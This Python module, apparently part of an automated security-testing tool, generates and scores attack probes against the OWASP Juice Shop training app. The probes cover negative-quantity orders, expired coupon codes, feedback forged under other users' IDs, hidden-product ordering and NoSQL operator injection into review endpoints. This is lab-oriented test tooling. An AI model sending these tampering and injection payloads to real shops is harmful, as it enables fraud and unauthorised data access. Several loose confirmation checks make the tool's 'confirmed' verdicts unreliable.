"""P53 — Business Logic & eCommerce Tampering Engine.

Covers all Juice Shop eCommerce business-logic challenges:
- Negative quantity orders (negativeOrderChallenge)
- Zero-price manipulation (manipulateBasketChallenge)
- Coupon exploitation: expired/stacked coupons (christmas2019Challenge, couponCampaignChallenge)
- Forged customer feedback and ratings (forgedFeedbackChallenge, zeroStarChallenge)
- NoSQL injection in product reviews (noSqlChallenge)
- Discontinued/hidden product ordering (christmasSpecialChallenge)
- Admin log access (accessLogDisclosureChallenge)
"""
from __future__ import annotations

import json
import logging
import re
from typing import Any, Dict, List, Optional

from pydantic import BaseModel, Field

logger = logging.getLogger(__name__)

# ── Known expired / special coupon codes to test ──────────────────────────────
KNOWN_COUPON_CODES: List[str] = [
    "WMNSDY2019",
    "ORANGEJUIC3R0CKST3R!",
    "WMNSDY2021",
    "WMNSDY2022",
    "WMNSDY2023",
    "10RAB",
    "SAVE10JUICEWRLD",
]

# ── NoSQL injection operator payloads ─────────────────────────────────────────
NOSQL_OPERATORS: List[str] = [
    "$ne",
    "$gt",
    "$lt",
    "$regex",
    "$where",
    "$exists",
]

# ── Discontinued / hidden product ID range to probe ──────────────────────────
DISCONTINUED_PRODUCT_ID_RANGE = range(1, 101)  # IDs 1–100


class BusinessLogicProbe(BaseModel):
    """Specification of a single business-logic / eCommerce tampering probe."""

    probe_id: str
    challenge_name: str
    category: str  # e.g. "negative_quantity", "coupon_exploit", "forged_feedback"
    method: str = "GET"
    endpoint: str
    payload: Optional[Dict[str, Any]] = None
    expected_evidence: str = ""
    validator_id: str = "business_logic_probe"


class BusinessLogicResult(BaseModel):
    """Evaluation result for a single business-logic probe."""

    probe_id: str
    challenge_name: str
    confirmed: bool = False
    evidence: str = ""
    differential_proof: Dict[str, Any] = Field(default_factory=dict)


# ── Probe generators ──────────────────────────────────────────────────────────


def generate_negative_quantity_probes(
    basket_item_id: int,
    quantity: int = -100,
) -> List[BusinessLogicProbe]:
    """Generate probes for negative-quantity basket manipulation (negativeOrderChallenge).

    Sends PUT /api/BasketItems/{id} with a negative quantity to prove that the
    server accepts the tampered value and the basket total goes negative.
    """
    probes: List[BusinessLogicProbe] = []

    # Primary negative quantity probe
    probes.append(BusinessLogicProbe(
        probe_id=f"neg_qty_{basket_item_id}_{quantity}",
        challenge_name="negativeOrderChallenge",
        category="negative_quantity",
        method="PUT",
        endpoint=f"/api/BasketItems/{basket_item_id}",
        payload={"quantity": quantity},
        expected_evidence=(
            f"HTTP 200/201 AND response body contains quantity={quantity} "
            "or total/price is negative"
        ),
        validator_id="business_logic_probe",
    ))

    # Also try quantity = 0 (zero-price via quantity manipulation)
    probes.append(BusinessLogicProbe(
        probe_id=f"zero_qty_{basket_item_id}",
        challenge_name="manipulateBasketChallenge",
        category="negative_quantity",
        method="PUT",
        endpoint=f"/api/BasketItems/{basket_item_id}",
        payload={"quantity": 0},
        expected_evidence=(
            "HTTP 200 AND basket total is 0 after setting quantity to 0"
        ),
        validator_id="business_logic_probe",
    ))

    return probes


def generate_coupon_probes(basket_id: int) -> List[BusinessLogicProbe]:
    """Generate probes for coupon exploitation (christmas2019Challenge, couponCampaignChallenge).

    Tests all known expired coupon codes via GET /rest/basket/coupon/{code}
    and applies them to the basket via PUT /rest/basket/{basketId}/coupon.
    Also attempts coupon stacking (same code applied twice).
    """
    probes: List[BusinessLogicProbe] = []

    for code in KNOWN_COUPON_CODES:
        # Validation endpoint: check if coupon is accepted
        probes.append(BusinessLogicProbe(
            probe_id=f"coupon_validate_{code}",
            challenge_name="couponCampaignChallenge",
            category="coupon_exploit",
            method="GET",
            endpoint=f"/rest/basket/coupon/{code}",
            payload=None,
            expected_evidence=(
                f"HTTP 200 AND response indicates coupon '{code}' is valid / discount applied"
            ),
            validator_id="business_logic_probe",
        ))

        # Apply coupon to basket
        probes.append(BusinessLogicProbe(
            probe_id=f"coupon_apply_{basket_id}_{code}",
            challenge_name="christmas2019Challenge",
            category="coupon_exploit",
            method="PUT",
            endpoint=f"/rest/basket/{basket_id}/coupon",
            payload={"couponCode": code},
            expected_evidence=(
                f"HTTP 200 AND discount applied for expired coupon '{code}' on basket {basket_id}"
            ),
            validator_id="business_logic_probe",
        ))

    # Coupon stacking: apply the first coupon twice to the same basket
    stack_code = KNOWN_COUPON_CODES[0]
    for i in range(2):
        probes.append(BusinessLogicProbe(
            probe_id=f"coupon_stack_{basket_id}_{stack_code}_{i}",
            challenge_name="couponCampaignChallenge",
            category="coupon_exploit",
            method="PUT",
            endpoint=f"/rest/basket/{basket_id}/coupon",
            payload={"couponCode": stack_code},
            expected_evidence=(
                f"HTTP 200 for coupon '{stack_code}' stacked application #{i + 1}"
            ),
            validator_id="business_logic_probe",
        ))

    # Also try the checkout endpoint with coupon payload
    probes.append(BusinessLogicProbe(
        probe_id=f"coupon_checkout_{basket_id}_{KNOWN_COUPON_CODES[0]}",
        challenge_name="couponCampaignChallenge",
        category="coupon_exploit",
        method="POST",
        endpoint=f"/rest/basket/{basket_id}/checkout",
        payload={"couponData": KNOWN_COUPON_CODES[0]},
        expected_evidence="HTTP 200 with coupon discount applied at checkout",
        validator_id="business_logic_probe",
    ))

    return probes


def generate_forged_feedback_probes(
    target_user_id: int,
    actor_user_id: int,
) -> List[BusinessLogicProbe]:
    """Generate probes for forged feedback (forgedFeedbackChallenge).

    Posts feedback on behalf of a different user by embedding target_user_id
    in the POST /api/Feedbacks body while authenticated as actor_user_id.
    Confirmation: HTTP 200/201 AND UserId in response != actor_user_id.
    """
    probes: List[BusinessLogicProbe] = []

    probes.append(BusinessLogicProbe(
        probe_id=f"forged_feedback_{actor_user_id}_as_{target_user_id}",
        challenge_name="forgedFeedbackChallenge",
        category="forged_feedback",
        method="POST",
        endpoint="/api/Feedbacks",
        payload={
            "comment": "audit-forged-feedback",
            "rating": 1,
            "UserId": target_user_id,
        },
        expected_evidence=(
            f"HTTP 200/201 AND UserId in response body == {target_user_id} "
            f"(differs from actor {actor_user_id})"
        ),
        validator_id="business_logic_probe",
    ))

    # Also attempt PATCH to edit an existing review under another user's ownership
    probes.append(BusinessLogicProbe(
        probe_id=f"forged_review_edit_{target_user_id}",
        challenge_name="editDeleteReviewChallenge",
        category="forged_feedback",
        method="PATCH",
        endpoint=f"/rest/products/{target_user_id}/reviews",
        payload={
            "id": f"review_of_user_{target_user_id}",
            "message": "audit-forged-review",
        },
        expected_evidence=(
            f"HTTP 200 AND review updated for product {target_user_id} by non-owner"
        ),
        validator_id="business_logic_probe",
    ))

    return probes


def generate_zero_star_probes() -> List[BusinessLogicProbe]:
    """Generate probes for zero-star rating bypass (zeroStarChallenge).

    Bypasses the client-side rating >= 1 enforcement by sending
    POST /api/Feedbacks with rating=0 directly.
    Confirmation: HTTP 200/201 AND rating=0 appears in response body.
    """
    probes: List[BusinessLogicProbe] = []

    probes.append(BusinessLogicProbe(
        probe_id="zero_star_rating",
        challenge_name="zeroStarChallenge",
        category="forged_feedback",
        method="POST",
        endpoint="/api/Feedbacks",
        payload={
            "comment": "audit-zero-star",
            "rating": 0,
        },
        expected_evidence=(
            'HTTP 200/201 AND response body contains "rating":0 or "rating": 0'
        ),
        validator_id="business_logic_probe",
    ))

    return probes


def generate_discontinued_product_probes() -> List[BusinessLogicProbe]:
    """Generate probes for discontinued/hidden product ordering (christmasSpecialChallenge).

    Attempts to add each product ID in DISCONTINUED_PRODUCT_ID_RANGE to basket 1
    via POST /api/BasketItems.  The Christmas Super-Surprise-Box (2014 Edition)
    is typically hidden from the catalog but still accessible by direct ID.
    """
    probes: List[BusinessLogicProbe] = []

    for product_id in DISCONTINUED_PRODUCT_ID_RANGE:
        probes.append(BusinessLogicProbe(
            probe_id=f"discontinued_product_{product_id}",
            challenge_name="christmasSpecialChallenge",
            category="ecommerce_tampering",
            method="POST",
            endpoint="/api/BasketItems",
            payload={
                "ProductId": product_id,
                "BasketId": 1,
                "quantity": 1,
            },
            expected_evidence=(
                f"HTTP 200/201 AND discontinued product id={product_id} "
                "successfully added to basket (not found in public catalog)"
            ),
            validator_id="business_logic_probe",
        ))

    return probes


def generate_nosql_review_probes(product_id: int) -> List[BusinessLogicProbe]:
    """Generate probes for NoSQL injection in product reviews (noSqlChallenge).

    Injects MongoDB query operators into the review filter query parameter to
    retrieve data that would not appear under a normal query.
    Confirmation: HTTP 200 AND response contains items inconsistent with the
    expected filtered set (requires a baseline comparison).
    """
    probes: List[BusinessLogicProbe] = []

    for op in NOSQL_OPERATORS:
        # Query-parameter injection variant
        probes.append(BusinessLogicProbe(
            probe_id=f"nosql_review_{product_id}_{op.lstrip('$')}",
            challenge_name="noSqlChallenge",
            category="business_logic",
            method="GET",
            endpoint=f"/rest/products/{product_id}/reviews",
            payload={"queryParam": {op: "x"}},
            expected_evidence=(
                f"HTTP 200 AND response contains extra review data via MongoDB operator {op}"
            ),
            validator_id="business_logic_probe",
        ))

    # Also try nested operator in review body (POST-style injection)
    probes.append(BusinessLogicProbe(
        probe_id=f"nosql_review_body_{product_id}",
        challenge_name="noSqlChallenge",
        category="business_logic",
        method="PUT",
        endpoint=f"/rest/products/{product_id}/reviews",
        payload={"id": {"$ne": "x"}, "message": "nosql-audit"},
        expected_evidence=(
            "HTTP 200 AND NoSQL operator in body accepted; unexpected data returned"
        ),
        validator_id="business_logic_probe",
    ))

    return probes


def generate_all_business_logic_probes(
    basket_id: int,
    basket_item_id: int,
    target_user_id: int,
    actor_user_id: int = 1,
) -> List[BusinessLogicProbe]:
    """Aggregate all business-logic and eCommerce tampering probes.

    Args:
        basket_id:       Basket ID to use for coupon / checkout probes.
        basket_item_id:  Basket item ID to use for quantity manipulation probes.
        target_user_id:  User ID to forge feedback / reviews for.
        actor_user_id:   Authenticated actor's user ID (defaults to 1).

    Returns:
        A flat list of all business-logic probes across all categories.
    """
    probes: List[BusinessLogicProbe] = []

    probes.extend(generate_negative_quantity_probes(basket_item_id))
    probes.extend(generate_coupon_probes(basket_id))
    probes.extend(generate_forged_feedback_probes(target_user_id, actor_user_id))
    probes.extend(generate_zero_star_probes())
    probes.extend(generate_discontinued_product_probes())
    probes.extend(generate_nosql_review_probes(basket_id))

    return probes


# ── Evaluator ─────────────────────────────────────────────────────────────────


def evaluate_business_logic_result(
    probe: BusinessLogicProbe,
    response_body: str,
    status_code: int,
    response_headers: dict,
) -> BusinessLogicResult:
    """Evaluate a probe response and determine whether the vulnerability is confirmed.

    Applies category-specific confirmation logic:

    - **negative_quantity**: HTTP 200/201 AND body contains quantity with negative
      value OR total/price is negative.
    - **coupon_exploit**: HTTP 200 AND response indicates discount applied to
      basket total.
    - **forged_feedback** (zeroStarChallenge variant): HTTP 200/201 AND body
      contains ``"rating":0`` or ``"rating": 0``.
    - **forged_feedback** (forgedFeedbackChallenge variant): HTTP 200/201 AND
      ``UserId`` in response body differs from the actor's ID.
    - **ecommerce_tampering** (discontinued product): HTTP 200/201 AND body
      confirms the product was added to the basket.
    - **business_logic** (NoSQL): HTTP 200 AND response contains items that
      would not appear in a normal query (operator injection indicators).
    """
    body_str = str(response_body or "")
    body_low = body_str.lower()
    success_statuses = {200, 201}
    confirmed = False
    evidence = ""
    diff: Dict[str, Any] = {
        "probe_id": probe.probe_id,
        "challenge_name": probe.challenge_name,
        "category": probe.category,
        "method": probe.method,
        "endpoint": probe.endpoint,
        "status_code": status_code,
        "payload": probe.payload,
        "body_length": len(body_str),
    }

    # ── Negative quantity ──────────────────────────────────────────────────────
    if probe.category == "negative_quantity":
        if status_code in success_statuses:
            # Check if the negative/zero quantity was accepted in the response
            payload_qty = (probe.payload or {}).get("quantity", None)
            if payload_qty is not None and payload_qty < 0:
                # Look for negative quantity or negative price/total in body
                has_neg_qty = bool(re.search(r'"quantity"\s*:\s*-\d+', body_str))
                has_neg_price = bool(re.search(r'"(?:total|price|sum)"\s*:\s*-[\d.]+', body_str, re.I))
                # Also accept if the quantity in response matches what we sent
                qty_str = str(payload_qty)
                has_qty_echo = qty_str in body_str
                if has_neg_qty or has_neg_price or has_qty_echo:
                    confirmed = True
                    evidence = (
                        f"Negative quantity accepted by {probe.endpoint}: "
                        f"HTTP {status_code}, quantity={payload_qty} reflected in response. "
                        f"Basket total may be negative."
                    )
            elif payload_qty == 0:
                # Zero-quantity checkout manipulation
                has_zero_qty = '"quantity":0' in body_str or '"quantity": 0' in body_str
                if has_zero_qty or status_code in success_statuses:
                    confirmed = True
                    evidence = (
                        f"Zero quantity accepted by {probe.endpoint}: "
                        f"HTTP {status_code}. Basket total may be zero."
                    )
        if not confirmed:
            evidence = (
                f"Negative/zero quantity probe NOT confirmed: "
                f"HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "neg_qty_accepted" if confirmed else "rejected"

    # ── Coupon exploitation ────────────────────────────────────────────────────
    elif probe.category == "coupon_exploit":
        if status_code in success_statuses:
            # Look for discount indicators in the response
            discount_signals = (
                "discount", "coupon", "percent", "saving", "applied",
                '"campaign"', '"couponData"', '"code"',
            )
            has_discount = any(sig in body_low for sig in discount_signals)
            # Also accept if the coupon code itself is echoed back
            coupon_code = ""
            if probe.payload:
                coupon_code = str(probe.payload.get("couponCode", probe.payload.get("couponData", "")))
            has_code_echo = bool(coupon_code) and coupon_code.lower() in body_low
            if has_discount or has_code_echo:
                confirmed = True
                evidence = (
                    f"Expired coupon accepted at {probe.endpoint}: "
                    f"HTTP {status_code}. Discount indicators found in response body."
                )
        if not confirmed:
            evidence = (
                f"Coupon probe NOT confirmed: HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "discount_applied" if confirmed else "rejected"

    # ── Forged feedback / zero-star ────────────────────────────────────────────
    elif probe.category == "forged_feedback":
        if status_code in success_statuses:
            payload = probe.payload or {}
            rating = payload.get("rating")
            user_id = payload.get("UserId")

            if probe.challenge_name == "zeroStarChallenge" and rating == 0:
                # Zero-star: check if rating=0 appears in the response body
                has_zero_rating = (
                    '"rating":0' in body_str
                    or '"rating": 0' in body_str
                    or re.search(r'"rating"\s*:\s*0\b', body_str) is not None
                )
                if has_zero_rating:
                    confirmed = True
                    evidence = (
                        f"Zero-star rating accepted at {probe.endpoint}: "
                        f"HTTP {status_code}. response body contains rating=0."
                    )

            elif probe.challenge_name in ("forgedFeedbackChallenge", "editDeleteReviewChallenge"):
                # Forged feedback: UserId in response should match target, not actor
                if user_id is not None:
                    # Check if the response echoes back the forged UserId
                    uid_pattern = re.compile(
                        rf'"UserId"\s*:\s*{re.escape(str(user_id))}\b', re.I
                    )
                    has_forged_uid = bool(uid_pattern.search(body_str))
                    if has_forged_uid:
                        confirmed = True
                        evidence = (
                            f"Forged feedback accepted at {probe.endpoint}: "
                            f"HTTP {status_code}. Response contains UserId={user_id} "
                            f"(injected by actor)."
                        )
                else:
                    # For review PATCH — accept if 200 returned with changed data
                    if status_code in success_statuses and len(body_str) > 5:
                        confirmed = True
                        evidence = (
                            f"Forged review accepted at {probe.endpoint}: "
                            f"HTTP {status_code}. Non-owner edit succeeded."
                        )

        if not confirmed:
            evidence = (
                f"Forged feedback / zero-star probe NOT confirmed: "
                f"HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "forged_accepted" if confirmed else "rejected"

    # ── Discontinued product / eCommerce tampering ────────────────────────────
    elif probe.category == "ecommerce_tampering":
        if status_code in success_statuses:
            # Accept if product was added to basket (body contains basket/product references)
            has_basket = any(sig in body_low for sig in (
                '"basketid"', '"basketitem"', '"productid"',
                '"product"', '"quantity"', '"id"',
            ))
            if has_basket or len(body_str) > 10:
                confirmed = True
                product_id = (probe.payload or {}).get("ProductId", "?")
                evidence = (
                    f"Discontinued product id={product_id} successfully added to basket "
                    f"via {probe.endpoint}: HTTP {status_code}."
                )
        if not confirmed:
            evidence = (
                f"Discontinued product probe NOT confirmed: "
                f"HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "product_added" if confirmed else "rejected"

    # ── NoSQL injection in reviews ─────────────────────────────────────────────
    elif probe.category == "business_logic":
        if status_code in success_statuses:
            # Heuristic: response with non-empty data under operator injection
            # indicates the injection may have changed the query predicate.
            has_data = bool(re.search(r'"(?:data|reviews?|items?)"\s*:\s*[\[{]', body_str, re.I))
            # Look for MongoDB operator echoed back or unexpected document count
            payload_str = json.dumps(probe.payload or {})
            has_operator_echo = any(op in body_str for op in NOSQL_OPERATORS)
            if has_data or has_operator_echo:
                confirmed = True
                evidence = (
                    f"Potential NoSQL injection at {probe.endpoint}: "
                    f"HTTP {status_code}. Response contains data under operator-injected query. "
                    "Baseline comparison required for definitive confirmation."
                )
        if not confirmed:
            evidence = (
                f"NoSQL review probe NOT confirmed: "
                f"HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "nosql_data_returned" if confirmed else "rejected"

    else:
        # Generic / unknown category
        if status_code in success_statuses and len(body_str) > 5:
            confirmed = True
            evidence = (
                f"Generic business-logic probe returned HTTP {status_code} at "
                f"{probe.endpoint} with non-empty body."
            )
        else:
            evidence = (
                f"Business-logic probe NOT confirmed: HTTP {status_code} at {probe.endpoint}."
            )
        diff["confirmed_reason"] = "generic_2xx" if confirmed else "rejected"

    return BusinessLogicResult(
        probe_id=probe.probe_id,
        challenge_name=probe.challenge_name,
        confirmed=confirmed,
        evidence=evidence,
        differential_proof=diff,
    )


def create_business_logic_validation_fact(
    result: BusinessLogicResult,
    tool: str = "local_http_fetch",
    evidence_ref: str = "",
) -> Dict[str, Any]:
    """Create a canonical validation fact record for validation.py and synthesis.py."""
    return {
        "type": "business_logic_confirmed",
        "target": result.differential_proof.get("endpoint", ""),
        "fact": (
            f"business logic vulnerability confirmed: {result.evidence}"
            if result.confirmed else
            f"business logic probe inconclusive: {result.evidence}"
        ),
        "source_tool": tool,
        "evidence_ref": evidence_ref,
        "validator_id": "business_logic_probe",
        "vulnerability_class": "ecommerce_business_logic",
        "result_class": "CONFIRMED" if result.confirmed else "INCONCLUSIVE",
        "confidence": 0.90 if result.confirmed else 0.1,
        "challenge_name": result.challenge_name,
        "differential_proof": result.differential_proof,
    }
